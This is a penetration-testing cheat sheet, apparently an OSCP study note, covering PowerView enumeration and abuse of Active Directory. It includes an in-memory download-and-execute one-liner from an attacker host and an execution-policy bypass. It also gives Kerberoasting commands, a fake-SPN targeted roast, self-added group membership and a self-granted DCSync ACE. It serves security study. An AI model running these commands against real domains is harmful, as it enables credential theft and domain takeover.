# Powerview

## When

You have a shell on a domain-joined Windows host and need to enumerate AD in detail: users, groups, computers, shares, sessions, ACLs, GPOs, trusts.

## Goal

Get the domain picture from inside the network, with more detail than `net.exe`, without uploading BloodHound.

## Load

```powershell
. .\PowerView.ps1
```

> The dot at the start loads the functions into the current session. Running `.\PowerView.ps1` alone executes the file and the functions disappear.

```powershell
IEX (New-Object Net.WebClient).DownloadString('http://<your-ip>/PowerView.ps1')
```

> In-memory load, nothing written to disk.

```powershell
Get-Command Get-DomainUser        # confirm it is loaded
```

> If the execution policy blocks the script: `powershell -ep bypass` or `Set-ExecutionPolicy -Scope Process Bypass`.

## Enumeration

### Domain

```powershell
Get-Domain
Get-DomainController
Get-DomainSID
Get-DomainPolicy
```

> `Get-DomainSID` is needed for Golden and Silver tickets. `Get-DomainPolicy` gives the password policy before any spray.

### Users

```powershell
Get-DomainUser
Get-DomainUser | select cn,pwdlastset,lastlogon
Get-DomainUser -Identity <user> -Properties *
Get-DomainUser | select samaccountname,description
```

> `description` often contains passwords. `-Properties *` shows every attribute of one account.

### Groups

```powershell
Get-DomainGroup
Get-DomainGroup "<group>" | select member
Get-DomainGroupMember -Identity "<group>" -Recurse
```

> `-Recurse` resolves nested groups. Without it you only see direct members.

### Computers

```powershell
Get-DomainComputer
Get-DomainComputer | select dnshostname,operatingsystem,operatingsystemversion
```

### Shares

```powershell
Find-DomainShare
Find-DomainShare -CheckShareAccess
```

> `-CheckShareAccess` returns only the shares your user can read. Then browse with `ls \\<host>\<share>\`.

### Logged-on users and sessions

```powershell
Get-NetSession -ComputerName <host> -Verbose
Find-DomainUserLocation
```

> `Find-DomainUserLocation` finds the machines where a specific user is logged on: the fastest way to find a Domain Admin session.

### Local admin access

```powershell
Find-LocalAdminAccess
Test-AdminAccess -ComputerName <host>
```

> `Find-LocalAdminAccess` checks every domain computer for local admin rights with the current user. `Test-AdminAccess` checks a single host.

### Service Principal Names

```powershell
Get-DomainUser -SPN | select samaccountname,serviceprincipalname
```

> Accounts with an SPN are Kerberoastable. Next: [[OSCP/TTP/🗄️ Active Directory/Credential Access/Kerberoasting|Kerberoasting]].

### Object permissions (ACL)

```powershell
Get-ObjectAcl -Identity <identity>
Get-ObjectAcl -Identity "<identity>" | ? {$_.ActiveDirectoryRights -eq "GenericAll"} | select SecurityIdentifier,ActiveDirectoryRights
```

> The second form answers "who has GenericAll on this object". Swap `GenericAll` for `GenericWrite`, `WriteDACL`, `WriteOwner`, `ForceChangePassword`.

```powershell
Find-InterestingDomainAcl
```

> Finds ACLs in the domain where modification rights are granted to non-built-in objects: the edges BloodHound would show.

### Translate a SID

```powershell
Convert-ADName <SID>
ConvertTo-SID <domain\user>
```

> `Get-ObjectAcl` returns SIDs. Translate them before deciding whether the edge is useful.

## Attacks

### Kerberoast from the host

```powershell
Invoke-Kerberoast -OutputFormat Hashcat
Get-DomainSPNTicket -SPN <spn>
```

> `Invoke-Kerberoast` requests the tickets and returns the hashes ready for hashcat `-m 13100`.

### Add yourself to a group

```powershell
Add-DomainGroupMember -Identity "<group>" -Members <user>
```

> Needs `AddMember` or `GenericAll` on the group. Re-login to get the new token.

### Modify an object

```powershell
Set-DomainObject -Identity <user> -Set @{serviceprincipalname='fake/spn'}
```

> Used for targeted Kerberoasting: set an SPN on an account you can write to, then roast it.

### Grant yourself DCSync

```powershell
Add-DomainObjectAcl -TargetIdentity "DC=<domain>,DC=<tld>" -PrincipalIdentity <user> -Rights DCSync
```

> Needs `WriteDACL` on the domain object. Then run [[DCSync|DCSync]].

## Function reference

### Misc

```text
Export-PowerViewCSV          thread-safe CSV append
Resolve-IPAddress            resolves a hostname to an IP
ConvertTo-SID                converts a user/group name to a SID
Convert-ADName               converts object names between formats
ConvertFrom-UACValue         converts a UAC int to human readable form
Add-RemoteConnection         pseudo-mounts a connection to a remote path with a credential object
Remove-RemoteConnection      destroys a connection created by Add-RemoteConnection
Invoke-UserImpersonation     creates a "runas /netonly" logon and impersonates the token
Invoke-RevertToSelf          reverts any token impersonation
Get-DomainSPNTicket          requests the Kerberos ticket for an SPN
Invoke-Kerberoast            requests service tickets for kerberoastable accounts
Get-PathAcl                  gets the ACLs for a local/remote file path
```

### Domain and LDAP

```text
Get-DomainDNSZone               enumerates the AD DNS zones
Get-DomainDNSRecord             enumerates the AD DNS records for a zone
Get-Domain                      returns the domain object
Get-DomainController            returns the domain controllers
Get-Forest                      returns the forest object
Get-ForestDomain                returns all domains in the forest
Get-ForestGlobalCatalog         returns all global catalogs
Find-DomainObjectPropertyOutlier finds objects with 'outlier' properties set
Get-DomainUser                  returns users
New-DomainUser                  creates a domain user
Get-DomainUserEvent             enumerates logon events (4624)
Get-DomainComputer              returns computers
Get-DomainObject                returns domain objects
Set-DomainObject                modifies a property of an object
Get-DomainObjectAcl             returns the ACLs of an object
Add-DomainObjectAcl             adds an ACE to an object
Find-InterestingDomainAcl       finds ACLs with modification rights for non-built-in objects
Get-DomainOU                    returns organizational units
Get-DomainSite                  returns sites
Get-DomainSubnet                returns subnets
Get-DomainSID                   returns the domain SID
Get-DomainGroup                 returns groups
New-DomainGroup                 creates a domain group
Get-DomainManagedSecurityGroup  returns security groups with a manager set
Get-DomainGroupMember           returns the members of a group
Add-DomainGroupMember           adds a user or group to a group
Get-DomainFileServer            returns servers likely acting as file servers
Get-DomainDFSShare              returns distributed file systems
```

### GPO

```text
Get-DomainGPO                           returns GPOs
Get-DomainGPOLocalGroup                 returns GPOs that modify local group membership
Get-DomainGPOUserLocalGroupMapping      machines where a user/group is in a local group, via GPO
Get-DomainGPOComputerLocalGroupMapping  local group membership for a machine, via GPO
Get-DomainPolicy                        returns the default domain policy
```

### Computer enumeration

```text
Get-NetLocalGroup              enumerates local groups on a machine
Get-NetLocalGroupMember        enumerates members of a local group
Get-NetShare                   returns open shares on a machine
Get-NetLoggedon                returns users logged on a machine
Get-NetSession                 returns session information
Get-RegLoggedOn                who is logged on, via remote registry
Get-NetRDPSession              RDP session information
Test-AdminAccess               tests local admin access to a machine
Get-NetComputerSiteName        returns the AD site of a machine
Get-WMIRegProxy                enumerates the proxy server and WPAD contents
Get-WMIRegLastLoggedOn         returns the last user who logged on
Get-WMIRegCachedRDPConnection  outgoing RDP connections
Get-WMIRegMountedDrive         saved network mounted drives
Get-WMIProcess                 processes and their owners
Find-InterestingFile           searches files matching specified criteria
```

### Threaded meta-functions

```text
Find-DomainUserLocation        machines where specific users are logged on
Find-DomainProcess             machines where specific processes are running
Find-DomainUserEvent           logon events for specified users
Find-DomainShare               reachable shares on domain machines
Find-InterestingDomainShareFile files matching criteria on readable shares
Find-LocalAdminAccess          machines where the current user is local admin
Find-DomainLocalGroupMember    members of a local group across the domain
```

### Trusts

```text
Get-DomainTrust                returns domain trusts
Get-ForestTrust                returns forest trusts
Get-DomainForeignUser          users in groups outside their own domain
Get-DomainForeignGroupMember   groups with members outside their own domain
Get-DomainTrustMapping         enumerates all trusts, then the trusts of each domain found
```

## Next

| Finding | Go to |
| --- | --- |
| Account with an SPN | [[OSCP/TTP/🗄️ Active Directory/Credential Access/Kerberoasting\|Kerberoasting]] |
| `GenericAll` / `GenericWrite` | targeted Kerberoast, password reset, Shadow Credentials |
| `WriteDACL` on the domain | grant yourself DCSync |
| Domain Admin session on a host | [[OSCP/TTP/🗄️ Active Directory/Credential Access/LSASS\|LSASS]] dump |
| Local admin on a host | dump LSASS, then move again |
| Need the full playbook | [[OSCP/TTP/🗄️ Active Directory/Playbook\|Assumed Breach]] |

## Related

- [[OSCP/TTP/🗄️ Active Directory/Enumeration/Index|Enumeration]]
- [[LDAPSearch.ps1|LDAPSearch.ps1]]
- [[OSCP/TTP/🗄️ Active Directory/Enumeration/Tools/net.exe|net.exe]]
- [[Notes Theory|Notes Theory]]

## References

- https://powersploit.readthedocs.io/en/latest/Recon/
